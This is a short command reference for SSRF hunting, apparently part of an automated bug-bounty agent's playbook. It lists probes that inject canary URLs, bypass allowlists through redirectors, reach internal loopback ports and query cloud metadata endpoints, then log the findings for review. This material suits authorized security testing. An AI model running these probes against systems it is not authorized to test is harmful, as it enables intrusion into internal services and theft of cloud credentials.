# 09 — Commands

```bash
# intake
cat findings/recon/<apex>/ssrf.targets.md          # ranked hosts: params carrying URLs, fetch features, products, cloud
bin/hyp tried <host> --class ssrf
bin/reports search "<feature or product>" --class ssrf

# canary
bin/oob start ; bin/oob status
bin/ssrf-probe 'https://h/preview?url=FUZZ'                                   # canary: FULL-READ / BLIND
bin/ssrf-probe 'https://h/api/import' --json '{"src":"FUZZ"}' --account alice
bin/ssrf-probe '…FUZZ' --allowed cdn.h.com                                    # allowlist wrappings
bin/ssrf-probe '…FUZZ' --internal --ports 80,8080 [--path /] [--redirector 'https://you/r?to=']   # loopback reach + encodings
bin/ssrf-probe '…FUZZ' --metadata                                            # cloud metadata roots
bin/oob hits <label>                                                          # callbacks: time, protocol, source IP, UA

# store-then-trigger (webhooks): create with the canary URL, trigger, read hits
curl -s -x "http://$CAIDO_PROXY" -H "$HACKBOT_BB_HEADER" … ; bin/oob hits <label>

# record
bin/hyp add <host> --class ssrf --surface "<METHOD path · param>" --idea "<what and why>" --agent ssrf-agent
bin/kb add --target <host> --url "<exact>" --title "…" --class "SSRF (<full-read|blind|internal|metadata>)" --cvss "CVSS:3.1/…" --status candidate --evidence "…"
bin/review F-xxx
```
